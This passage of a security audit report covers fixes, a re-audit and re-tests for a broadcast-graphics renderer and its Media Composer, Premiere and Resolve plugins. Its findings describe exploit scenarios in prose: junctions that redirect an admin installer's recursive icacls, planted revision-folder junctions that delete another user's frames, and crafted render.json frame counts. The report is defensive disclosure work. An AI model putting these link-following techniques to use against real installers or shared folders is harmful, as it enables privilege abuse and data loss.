Fixed on branch `security/fix-findings` (2026-11-19). The live tests T1–T8 were run again against the fixed code with the same harmless payloads; new regression tests cover the service fixes (`apps/renderer/test/service.test.js`, "security: …"), the zip limits (`packages/core/test/spxpack.test.js`) and the effect's parameter checks (`plugins/avid-avx/test/core_test.cpp`).

| ID | Fix | Re-test |
|---|---|---|
| V1 | The editor's preview runs on a **separate local server** (another port, so another origin) that serves only the runtime and graphic files, no `/api`. The preview iframe is sandboxed (`allow-scripts allow-same-origin` on that other origin), and the editor talks to it only with `postMessage`. The API accepts the token **only in the `X-Ograf-Token` header**; the editor removes it from its address on start, and fetches the timeline frame with the header (blob URL). The editor page sends no referrer. | T4: the graphic's `top.location.search` is blocked ("Blocked a frame … from accessing a cross-origin frame"); T5: no library added. The preview still renders the graphic (checked on screen). |
| V2 | `/reveal` opens only a real folder (not a link) whose real path is inside the jobs folder; the `reveal` hook opens only existing folders. | T7: HTTP 404, `frames.cmd` not run. |
| V3 | The effect reads `rendererCommand` only from the user's own `%APPDATA%` config. The installer makes `C:\ProgramData\OGraf NLE` Administrators' own (removes a link in its place, sets the owner, resets the ACL: SYSTEM and Administrators full control, Users read only) and writes a new `config.json`. | Installer compiled; code review. |
| V4 | `serveFile` compares real paths: a junction or symlink can't lead out of the served folder (both servers, and background renders). | T6: HTTP 403 on both servers; normal graphic files still 200. |
| V5 | New `resolveConfiguredRef`: refs from requests and job files must be a configured folder alias or `alias:sub/path`, with no `..`, no absolute or network path, and no link leading out. Used for graphic refs (preview, PATCH/POST jobs, plans, app renders), `?jobs=` and rundown lookups. Plain paths only for jobs folders the app opened itself (command line) and the user's own `Documents\OGraf\Jobs`. Request bodies may not name network paths for import files, library folders or export destinations (dialogs are unaffected). The command-line tool keeps plain paths. | T9 via API: absolute, UNC and `..` refs → 400. |
| V6 | The effect keeps a sequence's jobs folder only if it is a configured alias (`isSafeJobsRef`); the stored folder hint is used only inside a configured jobs root. | 19 new checks in `core_test.cpp` (156 pass). |
| V7 | The installer refuses drive roots, Windows, Program Files, ProgramData, the install folder, `AppData`, `..`, and any path through a junction or link as the jobs folder. | Wizard tested (no-admin throwaway build, never installed): `C:\Program Files\X`, `D:\`, `C:\Windows\Temp\ograf` and a path through a junction refused; `C:\OGraf\Jobs` and `D:\OGrafJobs` accepted. |
| V8 | `render.json` numbers are validated (sizes 0 or 1–16384, frame counts in range); the frame-size arithmetic can't reach 0; read-ahead threads catch exceptions. | The crafted `render.json` from the report is rejected and logged (smoke tool), no crash. |
| V9 | All permission requests and checks are denied; no window may open new windows or navigate away from `http://127.0.0.1:<port>` or the app's files. | Code; renderer tests pass. |
| V10 | Revision names are checked (`rev-NNNN`) in `/revert` and `/export` before anything else, and in `readRenderInfo` for every caller. | T8: HTTP 400 "Invalid revision". |
| V11 | Zip limits: 512 MB per entry, 2 GB per pack, 20 000 entries; an entry is never inflated beyond its declared size. | New test: an entry claiming 1 000 bytes that unpacks to 10 MB is refused. |
| V12 | The effect trusts the renderer only when its health reply names the pid from `service.json` and that process is running. | Code; smoke tool talks to the running renderer. |

**Drive-by protections re-checked (T1–T3):** unchanged: 401 without token, 421 for a foreign Host, no CORS.

### Still open

* **Shared jobs folder without NEXIS (`C:\OGraf\Jobs`).** All users still have Modify on it, so one user can change another's jobs, including pointing a graphic ref at a folder they created inside that jobs root (`local:evilgfx`, allowed because it is inside a configured root). After the fixes such a graphic runs only sandboxed on the preview origin, without the token, the API or links out of its folder, so it can show wrong pictures but not act as the victim. Narrowing the ACL to "create folders" plus `CREATOR OWNER` full control would stop it; that changes how colleagues share graphics on one computer, so it is a decision for the team.
* **Computers with only the standalone renderer installer** don't get the ProgramData protection (that installer doesn't write a machine config). The renderer still reads `C:\ProgramData\OGraf NLE\config.json` if someone creates it: roots and libraries only (no commands since V3), but another user could add a library for everyone.
* **Installer timing:** the jobs folder is checked on the wizard page and the permissions are set a moment later during install; a link created in between is not caught.
* **CSP for graphics:** the preview runtime still has no CSP, so a graphic can load and send data to the internet. Many real graphics load web fonts or images, so a strict CSP needs a decision on what graphics may load.
* **Tested outside the NLEs only:** the effect changes were built and checked with unit checks and the smoke tool, not yet in Media Composer; the Premiere panel was not changed. *(Done since: every Media Composer release from 0.1.13 to 1.3.2 was tested in Media Composer.)*

## 5. Re-audit of the changes up to 1.3.2 (2026-12-03)

### Scope and method

The audit covered every change between the fixed code of section 4 and the released 1.3.2, in both repositories. It used the same threat model (section 2) and the same audit prompt (section 1).

| Part | What is new or changed |
|---|---|
| Renderer and core | Archiving and restoring unused graphics, revision cleanup, the *Disk usage* window and its API, removing SPX rundowns, Resolve title export, the SPX file dialog for Resolve, new CLI commands |
| Media Composer effect | Asking the renderer to restore an archived graphic, and waiting for it while rendering |
| Media Composer installer | The local jobs folder page, `/LOCALJOBS=`, editions, closing the renderer |
| Premiere | Panel flows (rundown removal, restore polling), the new per-user setup, the `.ccx` builder |
| DaVinci Resolve | `OGraf_SPX_Import.py` (new) and the renderer endpoints it uses |
| Linux and macOS | `build-renderer.sh`, `after-pack.cjs`, the electron-builder settings, the *Renderer packages* workflow |

**Method:**
1. Three parallel code reviews (renderer and core; effect and installers; Resolve, Premiere and packaging), with taint analysis from source to sink.
2. Every finding was checked again in the code.
3. Reproductions:
   * R2 and R3 were reproduced against the real modules, with scripts that used temporary folders only.
   * R1's precondition was tested with `icacls` on throwaway folders.
   * R6 was checked on an Ubuntu 22.04 test computer.
4. The regression tests were run again: 205 unit tests, and the 16 service tests including the security test from section 4. All pass.

**Overall:**
* The service is still closed to web pages and graphics. Every new endpoint goes through the token and Host checks, and none accepts plain, network or `..` paths.
* The new risks come from **files in shared jobs folders** that another user or a NEXIS writer can plant (R2–R4, R8), and from the **installers following links** (R1, R9).
* No memory-safety bug was found in the new C++ code.
* The Resolve import writes no Fusion `.setting` or Lua files, only JSON manifests, so SPX texts can't inject code.

### Findings at a glance

| ID | Severity | Finding | Verified |
|---|---|---|---|
| R1 | Medium | The Media Composer installer's ACL commands on `C:\ProgramData\OGraf NLE` follow junctions inside it, if a normal user created the folder in advance | `icacls` test (junction followed), code |
| R2 | Low | The Resolve title export can copy a whole jobs folder into the user's profile | Reproduced (temp folders) |
| R3 | Low | Archiving follows a junction in place of a revision folder and deletes frames outside the jobs folder | Reproduced (temp folders) |
| R4 | Low | A restore trusts the frame counts in `render.json`, and Premiere starts restores automatically | Code |
| R5 | Low | The Resolve title export copies symbolic links from a graphic folder | Code, Node's documented behaviour |
| R6 | Low | On Linux, `service.json` (with the service token) is created readable by everyone | Checked on Ubuntu 22.04 |
| R7 | Low | The Resolve script trusts a renderer reply without a pid (the V12 rule is missing there) | Code |
| R8 | Low | A planted `archived` marker makes *Render effect* in Media Composer wait minutes for every frame | Code |
| R9 | Low | The jobs folder refusal list (V7) misses other spellings of the same path | Code |

### Results

#### [Severity: Medium] – The installer's ACL commands follow junctions inside a pre-created folder (CWE-59, CWE-732)
* **Location:** the Media Composer installer (`OGrafNLE-MediaComposer.iss`):
  * `ProtectMachineConfigDir`: `icacls "<dir>" /setowner *S-1-5-32-544 /T` and `icacls "<dir>" /reset /T` on `C:\ProgramData\OGraf NLE`.
  * `[Dirs]` gives Users Modify on the local jobs folder.
* **Technical analysis:**
  * A normal user may create `C:\ProgramData\OGraf NLE` before the first install, or again after an uninstall, which deletes the folder. They may also create `C:\OGraf\Jobs`.
  * The V3 fix removes a link that stands in place of the folder itself, but not a junction *inside* it.
  * Tested 2026-12-03 on throwaway folders: `icacls /setowner /T` and `/reset /T` walk through a child junction. A file behind it lost its explicit ACL and inherited its real parent's.
  * So the installer, running as admin, takes ownership of and resets the ACLs of files a normal user points it at, for example another program's files that are locked down with explicit ACLs.
  * The jobs folder is not affected: Inno Setup's `Permissions: users-modify`, like a plain `icacls /grant` without `/T`, stops at a child junction. Only the junction object gets the entry; tested with a throwaway installer.
* **Exploit scenario:**
  1. Before an install, a normal user creates `C:\ProgramData\OGraf NLE\j` as a junction to a folder whose files have tighter ACLs than their parent.
  2. The admin installs.
  3. Those files now carry their parent's inherited ACL and are owned by Administrators.
* **Remediation:**
  * Never recurse into a folder another user may have built: run `icacls` on the folder itself, without `/T`. Its new ACL reaches its own children by inheritance, which stops at junctions. The folder only holds `config.json`, which is rewritten anyway.

#### [Severity: Low] – The Resolve title export can copy a whole jobs folder (CWE-400, CWE-73)
* **Location:** `apps/renderer/src/resolve-titles.js`, `exportResolveTitles` and `copyTemplate`, called from `POST /api/rundowns/:id/resolve-titles` and the `resolve-titles` CLI command.
* **Technical analysis:**
  * The source is an item's graphic ref in `rundown.json`, in a jobs folder others can write.
  * `resolveConfiguredRef` accepts a bare alias, so `nexis#evil.ograf.json` resolves to the jobs root itself. The manifest only has to exist at the top of that root.
  * `copyTemplate` then copies the whole root, every job's frames, into the user's Resolve titles folder. There is no size or file limit, and on NEXIS that can be terabytes.
* **Exploit scenario:** a shared-folder writer changes a rundown's `rundown.json` between the Resolve script's import and its export, or before a later export. A malicious SPX Pack alone can't do it, because the import writes its own refs. Reproduced with temp folders: the export copied a job's frames into the titles folder.
* **Remediation:**
  * Require `alias:sub/path` with a non-empty path.
  * Refs into a jobs root must lie under `rundowns/<this rundown>/templates/`.
  * Give `copyTemplate` a size and file budget.

#### [Severity: Low] – Archiving follows a junction in place of a revision folder (CWE-59)
* **Location:** `packages/core/src/jobstore.js`:
  * `revisions()` matches folder names only.
  * `archiveRevision` deletes `frames` and `fields` inside the revision folder.
  * `beginRestore` and `commitRestore` are affected the same way.
  * Callers: the automatic cleanup (`cleanup.js`, every 6 hours, every jobs root) and `POST /api/jobs/:id/archive`.
* **Technical analysis:** the same class of bug as V4. A `rev-NNNN` entry that is a junction is followed, so `frames` and `fields` in the junction's target are deleted.
* **Exploit scenario:**
  1. User A plants, in `C:\OGraf\Jobs`, an old-looking job whose `rev-0001` is a junction to a revision in user B's own `Documents\OGraf\Jobs`.
  2. B's renderer archives it and deletes B's frames.
  * Reproduced with temp folders.
  * Limits: A must know B's job id, a ULID that A can't list. The frames can usually be restored again.
* **Remediation:** accept job and revision folders only when they are real folders inside the root (move `realFolderInside` from `service.js` to core), and list only real folders in `revisions()`.

#### [Severity: Low] – A restore trusts the frame counts in `render.json` (CWE-20, CWE-400)
* **Location:** `apps/renderer/src/render-job.js`, `restoreRevision`: `durationFrames` and `tailFrames` come from `render.json` unchecked. It is triggered by `POST /api/revisions/used`, which the Premiere panel calls for an open project.
* **Technical analysis:**
  * The API limits (`MAX_TAIL_FRAMES`, `validateOutput`) are not applied here.
  * A planted `archived` file plus `render.json` with a huge `tailFrames` or `graphicFrames` makes the restore allocate a huge schedule, or write millions of tail frames until the disk is full.
  * `job.json` has the same gap on the Media Composer re-render path, which already existed before.
* **Remediation:** validate both numbers with the API's limits in `restoreRevision` and `renderJob`.

#### [Severity: Low] – The Resolve title export copies symbolic links (CWE-59)
* **Location:** `resolve-titles.js`, `copyTemplate`: `fs.cp` without `dereference` recreates links.
* **Technical analysis:**
  * A symbolic link in a graphic folder (SPX templates live in the jobs folder) is recreated in Resolve's titles folder, pointing anywhere.
  * Whether Resolve's own OGraf runtime then lets the graphic read the target was not checked.
  * On Windows, creating symbolic links needs Developer Mode or admin, so this mainly concerns Linux and macOS.
* **Remediation:** skip links in `copyTemplate`'s filter (`lstat`), the same rule as V4.

#### [Severity: Low] – On Linux, `service.json` is created readable by everyone (CWE-276)
* **Location:** `apps/renderer/src/service.js` (writing `service.json`) and `packages/core/src/util.js`, `writeFileAtomic`, which writes with no `mode`.
* **Technical analysis:**
  * On Linux, `127.0.0.1` is shared by all users, and the token is what protects the API.
  * With umask 022, `service.json` is 0644.
  * On the Ubuntu 22.04 test computer, `~/.config` and `~/.config/ograf-nle` are 0700, so other users can't reach it there. It is exposed where `~/.config` is more open, as on some server or custom images.
  * Windows (`%APPDATA%` ACL) and macOS (`~/Library` is 0700) are not affected.
* **Remediation:** create the config folder 0700 and write `service.json`, the config and the log 0600.

#### [Severity: Low] – The Resolve script trusts a renderer reply without a pid (CWE-940)
* **Location:** `plugins/davinci-resolve/OGraf_SPX_Import.py`, `Client.connect`: the pid check is skipped when the health reply has no pid.
* **Technical analysis:**
  * After a renderer crash, another local user who binds the port can answer the script.
  * They get the pack path and can show a made-up import report.
  * They can't make the script write files: the renderer writes the titles.
  * The C++ effect has this rule since V12.
* **Remediation:** require a pid in the reply that matches `service.json` and is running, as in the effect. Don't follow redirects.

#### [Severity: Low] – A planted `archived` marker stalls *Render effect* (CWE-400, CWE-835)
* **Location:** the Media Composer effect:
  * `effect.cpp`: the archive wait while rendering.
  * `store.cpp`: `Store::archived` and the pending check.
* **Technical analysis:**
  * While Media Composer renders, every frame of an archived revision waits up to 5 minutes for the restore.
  * Nothing remembers that a wait already timed out, so the next frame waits again.
  * A planted `archived` file plus a `rev-NNNN.restore.partial` folder, which blocks the renderer's restore, adds the pending wait and makes it about 10 minutes per frame. Only cancelling in Media Composer ends it.
  * A renderer crash during a restore leaves the same state for up to a day.
* **Remediation:**
  * Keep one give-up deadline per revision across frames, as the trim re-render already does.
  * Stop waiting when the renderer answers *busy* or *not archived*.
  * Count `archived` only when it is a regular file.

#### [Severity: Low] – The jobs folder refusal list (V7) misses other spellings (CWE-41, CWE-732)
* **Location:** `OGrafNLE-MediaComposer.iss`, `IsUnsafeLocalJobsDir`.
* **Technical analysis:** these gaps let an admin give Users Modify on the renderer or on another profile by mistake:
  * 8.3 short names (`C:\PROGRA~1\…`) aren't expanded before the comparison.
  * Only the installing admin's own AppData is refused, not other profiles.
  * The install folder may be chosen *inside* the jobs folder.
  * All of these need the admin to type the value, so this is a hardening gap.
* **Remediation:**
  * Resolve the long, final path before comparing.
  * Refuse everything under `C:\Users\` except `C:\Users\Public`.
  * Refuse an install folder inside the jobs folder, or hide the folder page as the renderer installer does.

### Found again, older than 1.3.0

* **`POST /api/revisions/used` touches network paths** (CWE-918). It existed at the time of the first audit, which missed it.
  * The media paths the Premiere panel reports from a project go to `fs.utimes` and file writes without the network-path check other request bodies have had since V5.
  * A handed-over project with a `\\host\…` clip path makes the renderer authenticate to that host. Premiere itself already does when it opens the project, so the extra risk is small.
  * The automatic restore added in 1.3.0 is correctly limited to configured jobs roots.
  * Fix: skip network paths, or mark only paths inside configured jobs roots.

### Hardening notes (not findings)

* **CI:** the *Renderer packages* workflow gives the whole run `contents: write`, also while `npm ci` runs install scripts.
  * Only people with write access can start it (tag push or manual run), so outsiders can't inject.
  * Fix: give the build `contents: read` and do the upload in its own job, set `persist-credentials: false`, and pass `inputs.version` through `env`.
* **Disk usage window:** the token stays in the window's address, unlike in the editor. The API doesn't accept it there, but it can end up in a log line.
* **Archiving on NEXIS** runs from every workstation, each with its own clock and config. One wrong clock or a tiny `archiveAfterDays` archives everyone's idle graphics. They can be restored, but clips stay offline until then.
* **The `.ccx` builder** packs the working tree, not git, so a stray untracked file would ship.
* **Tests:** `OGRAF_NLE_CONFIG` doesn't stop the machine config (`C:\ProgramData\OGraf NLE\config.json`) from being merged in. A test service on a computer whose machine config has NEXIS paths would see the real NEXIS jobs folder, and its cleanup could touch it. Tests should also set `OGRAF_NLE_MACHINE_CONFIG` to a temporary file.

### Controls verified as sound

* **Every new endpoint** goes through the token and Host checks:
  * disk usage, archive, restore, deleting a job or a rundown, Resolve titles;
  * `?jobs=` goes through `resolveConfiguredRef`;
  * job ids, revision names and rundown ids are checked.
* **The automatic restore** runs only in this computer's jobs roots, with configured graphic refs only (`strictRefs`), through the sandboxed capture path.
* **Deleting** a job, rundown or frames folder that is a junction removes only the link.
* **The Resolve export:**
  * writes JSON only;
  * cleans file and folder names (`safeName`);
  * replaces only folders it made itself (marker file);
  * can't be pointed at another titles folder through the API.
* **The SPX file dialog for Resolve** loads no content, sits behind a token-protected route, and is destroyed after use.
* **The Disk usage window:** context isolation, sandbox, no Node, strict CSP, all text through `textContent`, confirmation before deleting.
* **The Media Composer effect:**
  * `core.cpp`, `service.cpp` and `win.cpp` are unchanged since the fixes.
  * The V3, V6, V8 and V12 fixes are intact.
  * The new restore request sends only a checked job id and revision name, to loopback, with the token in a header, rate-limited.
* **The installers:**
  * V7 still applies to silent `/LOCALJOBS=`.
  * `taskkill` is called by absolute path with fixed arguments.
  * The Premiere setup installs per user, runs Adobe's installer from an admin-only folder, and unpacks to Setup's private temp folder.
* **Premiere:** the panel's manifest permissions are unchanged.
* **Linux and macOS:**
  * the machine config folders need root;
  * the `.deb` has no custom maintainer scripts;
  * the `runAsNode` fuse is off;
  * the codec-free FFmpeg download is checked against Electron's SHA-256 list.

### Still open from section 4

Not made worse by the changes:
* the shared `C:\OGraf\Jobs` (a precondition for R2–R4 and R8);
* no CSP for graphics. Since 1.1.0, imported graphics also run inside Resolve's own OGraf runtime, which this audit did not examine;
* standalone renderer installs without the ProgramData protection;
* the installer timing gap.

## 6. Fixes and re-test (2026-12-03)

Every finding was fixed with a regression test. Each test was run against the old code too: it fails there and passes after the fix (except R4's, which would really write two million files). The live checks used a throwaway renderer with temporary config, jobs and machine config folders. The effect and the Media Composer installer fixes (R1, R8, R9) are in the private repository and released in the Media Composer 1.3.3 installer. That installer was then tested in Media Composer: an admin install over 1.3.2, *Render effect*, archiving a graphic in the Disk usage window and *Render effect* restoring it.

| ID | Fix | Re-test |
|---|---|---|
| R1 | The installer runs `icacls /setowner` and `/reset` on `C:\ProgramData\OGraf NLE` itself only, without `/T`. Its new ACL reaches the folder's own children by inheritance, which stops at a junction. | Throwaway folders with a planted junction and an attacker's `Everyone:F` entry: the file behind the junction keeps its ACL; the folder ends with SYSTEM and Administrators full control, Users read only. Inno's `[Dirs] Permissions` was tested the same way and doesn't follow junctions. The script compiles. The 1.3.3 installer was installed as admin over 1.3.2; the folder ends with the ACL above. |
| R2 | In a jobs folder, the Resolve export copies only this rundown's own `rundowns/<id>/templates/` (real paths compared; the id from `rundown.json` checked). All copies of one export share a budget of 500 MB and 10,000 files; past it the item is skipped and its partial copy removed. | `resolve-titles.test.js`: a manifest planted at the top of a jobs folder (two ref spellings) is refused and no job folder copied; a bad rundown id gets nothing; an export over the budget is skipped and cleaned up. |
| R3 | `JobStore.assertRealFolders`: before cleaning, archiving, restoring or pruning, the job folder and the revision folder must be real folders right inside the jobs folder. `revisions()` lists real folders only. | `core.test.js`: a junction in place of a revision and a job folder that is a junction; every operation refuses and none of the victim's files are gone. *Archive and restore* still passes. |
| R4 | `checkFrameCounts`: renders and restores take at most 360,000 frames (2 hours at 50p) and 30,000 tail frames, also from `job.json` and `render.json`. The API's length got the same upper limit. | `service.test.js` against a real renderer: a planted `tailFrames: 2000000` makes the restore fail before anything is rendered; a planted `durationFrames: 1e9` makes the render fail; the API refuses 360,001 frames. |
| R5 | The Resolve export doesn't copy links (`lstat`). | Same test as R2: a junction in a template folder is not copied. |
| R6 | Linux and macOS: the config folder is created 0700 (an existing `ograf-nle` folder is tightened), `service.json` and the user config are written 0600. | `core.test.js`, and the same checks on the Ubuntu 22.04 test computer with umask 022: folder 700, `service.json` 600, an old 755 folder tightened. |
| R7 | The Resolve script uses the token only when the renderer's reply names the pid from `service.json` and that process runs (another user's process counts as not ours). No redirects, no proxy. | Python tests (a real local server answering 302 is not followed); live: connects to the real renderer, refuses once the pid in `service.json` is wrong. |
| R8 | The effect: once a *Render effect* wait for a render or restore has run out, the same job or revision isn't waited for again for 10 minutes (`WaitGate`, tested in `core_test.cpp`); a restore the renderer says isn't needed stops the wait. `archived` counts only as a regular file, in the effect and in the renderer. | 162 effect checks; `smoke.exe` against a throwaway renderer: a normal restore in 1.6 s, a folder called `archived` ignored. In Media Composer with the 1.3.3 installer: *Render effect* over an archived graphic restored it and rendered it. |
| R9 | The installer expands 8.3 short names before comparing, refuses every user's profile except `C:\Users\Public`, and refuses a jobs folder that holds the install folder. | A throwaway non-admin installer running the real functions: the old code accepts all four new cases, the new code refuses them; normal folders still pass. |
| Older miss | `/api/revisions/used` marks and restores only revisions in this computer's jobs folders (NEXIS included), compared case-insensitively on Windows. | `service.test.js`: a revision outside them gets no `used` file; one inside, sent in another case, is marked. |

**Hardening notes, all done:**

| Note | Change | Check |
|---|---|---|
| CI | The build is read-only and keeps no token; `inputs.version` goes through `env` and must look like a version; only a separate upload job, which runs no npm code, may write. | A manual run built both packages, the upload job skipped; on the v1.3.3 tag, the upload job attached the Linux and macOS packages to the release. |
| Disk usage window | Takes the token out of its address, as the editor does; a failed load is logged without it. | Unit tests. Opened from the tray with 1.3.3: it lists the graphics, and archiving from it works. |
| Archiving on NEXIS | Automatic archiving in a shared jobs folder (anything but this computer's `local` and Documents folders) waits at least 7 days, whatever a computer's `archiveAfterDays` says. `0` still means never. The guides say so. | `service.test.js`: with `archiveAfterDays: 1`, after 2 days only the local graphic is archived, after 8 days both. |
| `.ccx` builder | Packs only files git tracks. | A test with untracked files; the package's file list is unchanged. |
| Tests | Every test and tool that sets `OGRAF_NLE_CONFIG` also sets `OGRAF_NLE_MACHINE_CONFIG`; a test checks that they all do. | The check lists all five old places. |

**Still open:** the items under *Still open from section 4* above. They are decisions for the team, not bugs: the shared `C:\OGraf\Jobs` permissions, a CSP for graphics (and how Resolve's own OGraf runtime isolates them), the machine config on standalone renderer installs, and the installer's timing gap.

## 7. Review of the Resolve Media Pool import (2026-12-23)

**Scope:** the change that puts imported SPX titles in a Media Pool bin, with their files in `<jobs folder>/resolve-titles/` instead of the user's own Resolve titles folder, and the pack import it builds on. Same threat model as section 2.

**Method:** code review, reproductions with temporary folders, and the command lines of Resolve 21.2's running graphics processes on Windows.

| ID | Severity | Finding | Status |
|---|---|---|---|
| M1 | Medium | Everyone who can write to the jobs folder can change the code of imported titles, which Resolve then runs as the user who opens the project | **Accepted**, see below |
| M2 | Low | The import copies a graphic's whole folder into the jobs folder, also from a private library, so other files in it become readable to others | Documented in the guides |
| M3 | Low, also in 1.3.3 and earlier | The pack import writes through a link planted at `rundowns/<id>`, its `templates` folder or below, so the pack's files land outside the jobs folder (CWE-59) | Fixed |
| M4 | Hardening | A manifest's `main` could point outside the graphic's folder with `..` | Fixed |
| M5 | Hardening | The R2 check compared paths case-sensitively, and didn't refuse a folder that holds the jobs folder. Attempts to copy the jobs folder this way were stopped only by Node's own copy checks | Fixed |

**M1, accepted.** Titles stay in the jobs folder, shared or not, so that other computers can open the project. Everyone with write access there is trusted with the graphics, as they already are with a shared graphics library. What that trust covers:
* Resolve 21.2 on Windows starts its graphics processes with `--no-sandbox` and `--allow-file-access-from-files`, so a graphic may be able to read the user's files. This was seen on the command lines, not tried with a graphic.
* OGraf Renderer runs the same graphics in Chromium's sandbox.
* The guides now say to import only packs from people you trust.

**Fixes and tests**

| ID | Fix | Test |
|---|---|---|
| M3 | `ensureRealDir` creates folders one level at a time and refuses links. The pack import and the title export both use it; a link in place of a file is refused too. | `spxpack.test.js`: links planted at four levels, nothing is written behind them. It fails on the old code. `resolve-titles.test.js`: a link in place of `resolve-titles`. |
| M4 | `mainInside`: `..`, absolute paths and addresses are refused, and the item is reported as not imported. | `resolve-titles.test.js` |
| M5 | Paths are compared case-insensitively on Windows and macOS; a folder that holds a jobs folder is refused. | `resolve-titles.test.js` |

**Limit:** someone who can write to the jobs folder could still swap a folder for a link between the check and the write.
